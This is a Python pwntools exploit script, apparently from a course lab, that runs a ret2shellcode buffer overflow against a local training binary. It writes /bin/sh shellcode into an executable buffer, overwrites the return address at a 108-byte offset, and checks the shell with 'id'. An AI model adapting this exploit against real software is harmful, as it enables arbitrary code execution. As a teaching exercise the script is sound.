#!/usr/bin/env python3
"""ret2shellcode：把 shellcode 写进可执行的 buf2，再把返回地址指向 buf2。

课件里 buf2 位于 rwx 段；本机 glibc 默认只让栈可执行，
因此 build.sh 用 tools/execdata.py 把数据段标记为 RWE（见报告“环境适配”一节）。
"""
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2shellcode"
OFFSET = 108

elf = ELF(BIN)
buf2 = elf.symbols["buf2"]
shellcode = asm(shellcraft.sh())
log.success("buf2 = %#x, shellcode = %d bytes" % (buf2, len(shellcode)))

payload = shellcode.ljust(OFFSET, b"\x90") + p32(buf2)
log.info("payload = %d bytes" % len(payload))

p = process(BIN)
p.recv(timeout=0.3)
p.sendline(payload)

p.sendline(b"id; echo RET2SHELLCODE_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
